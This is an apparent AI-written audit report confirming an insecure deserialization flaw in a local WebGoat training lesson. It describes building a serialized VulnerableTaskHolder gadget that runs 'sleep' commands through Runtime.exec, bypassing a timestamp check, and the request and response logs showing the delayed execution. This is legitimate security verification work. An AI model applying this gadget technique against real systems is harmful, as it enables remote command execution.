# H7 Independent Audit — Insecure Deserialization

**Hypothesis:** Insecure deserialization lesson deserializes user-controlled data in a way that can alter program behavior or achieve code execution side effects.

**Class:** insecure-deserialization  
**Location:** lessons/deserialization → `POST /WebGoat/InsecureDeserialization/task`  
**Target:** http://localhost:8280/WebGoat  
**Auditor method:** independent-subagent (own gadget + requests; verifier evidence not read)

## Source basis (independent)

`VulnerableTaskHolder` (`serialVersionUID = 2`) implements `readObject` that:

1. `defaultReadObject()` then rejects timestamps outside a 10-minute window.
2. If `taskAction` starts with `sleep` or `ping` and length &lt; 22, runs `Runtime.getRuntime().exec(taskAction)`.

Endpoint `InsecureDeserializationTask.completed` Base64-decodes `token`, runs `ObjectInputStream.readObject()`, and marks the lesson complete when wall-clock delay during deserialize is between 3000–7000 ms (i.e. the gadget’s `sleep` actually ran).

## Independent reproduction

### Gadget

Lombok-free copy of `VulnerableTaskHolder` with matching package/name/`serialVersionUID=2`. Serialized via `ObjectOutputStream` + Base64.  
`requestedExecutionTime` set to `LocalDateTime.now(UTC).plusHours(2).minusMinutes(1)` so the container’s wall clock (observed ~UTC+2) accepts the object.

Command embedded: `sleep 5` / `sleep 4` (allowed prefix + length).

### Auth

- `GET /WebGoat/registration` then `POST /WebGoat/register.mvc` with `username=audith7f13971&password=Audit7ok&matchingPassword=Audit7ok&agree=agree` → HTTP 302 to `/attack`
- `POST /WebGoat/login` → HTTP 302 to `/welcome.mvc`, `JSESSIONID` established  
- User used in final run: `audith7f13971`

### Control (invalid token)

```
POST /WebGoat/InsecureDeserialization/task
Content-Type: application/x-www-form-urlencoded
token=AAAA
```

Response:

```
{
  "lessonCompleted" : false,
  "feedback" : "The serialization id does not match. Probably the version has been updated. Let's try again.",
  "feedbackArgs" : null,
  "output" : null,
  "outputArgs" : null,
  "assignment" : "InsecureDeserializationTask",
  "attemptWasMade" : true
}
HTTP=200 TIME=0.003899
```

`lessonCompleted: false` (invalid serialized payload; no RCE side effect).

### PoC (gadget token)

Fresh token generated immediately before POST (timestamp window).

```
POST /WebGoat/InsecureDeserialization/task
token=<base64 VulnerableTaskHolder taskAction="sleep 5">
```

Response:

```
{
  "lessonCompleted" : true,
  "feedback" : "Congratulations. You have successfully completed the assignment.",
  "feedbackArgs" : null,
  "output" : null,
  "outputArgs" : null,
  "assignment" : "InsecureDeserializationTask",
  "attemptWasMade" : true
}
HTTP=200 TIME=5.016080
```

Repeat with `sleep 4`:

```
{
  "lessonCompleted" : true,
  "feedback" : "Congratulations. You have successfully completed the assignment.",
  "feedbackArgs" : null,
  "output" : null,
  "outputArgs" : null,
  "assignment" : "InsecureDeserializationTask",
  "attemptWasMade" : true
}
HTTP=200 TIME=4.017020
```

## Verdict

**audited-confirmed.** Independently constructed Java serialized `VulnerableTaskHolder` with `taskAction=sleep N` was accepted by `POST /InsecureDeserialization/task`, executed on the server (multi-second request latency matching sleep), and returned `lessonCompleted: true`. Control garbage token did not. This demonstrates insecure deserialization of user-controlled data leading to OS command execution side effects.

## Notes

- Host TZ was PDT; container `LocalDateTime.now()` wall clock required ~UTC+2 for the 10-minute validity window (offset sweep: only +2 succeeded).
- Do not use tokens older than ~10 minutes relative to container local time.
